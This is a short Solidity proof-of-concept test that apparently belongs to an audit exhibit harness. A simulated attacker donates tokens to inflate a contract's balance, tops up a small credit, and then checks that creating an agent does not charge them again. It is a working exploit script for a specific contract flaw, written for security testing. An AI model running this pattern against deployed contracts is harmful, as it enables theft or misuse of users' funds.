// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L10b1_r2 is ExhibitHarness {
    address attacker = address(0xBEEF);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 1_000_000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _setup();

        vm.startPrank(attacker);
        // Donate to inflate contract balance (Euler-style donation)
        mockToken.transfer(address(blueprint), 900_000e18);
        // Approve and top up a small amount, credited to userTopUpMp
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();

        uint256 balBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );

        // Claim: attacker's prior top-up credit covers the cost, so no further tokens leave attacker
        assertEq(
            mockToken.balanceOf(attacker), balBefore, "attacker was charged despite top-up credit"
        );
    }
}
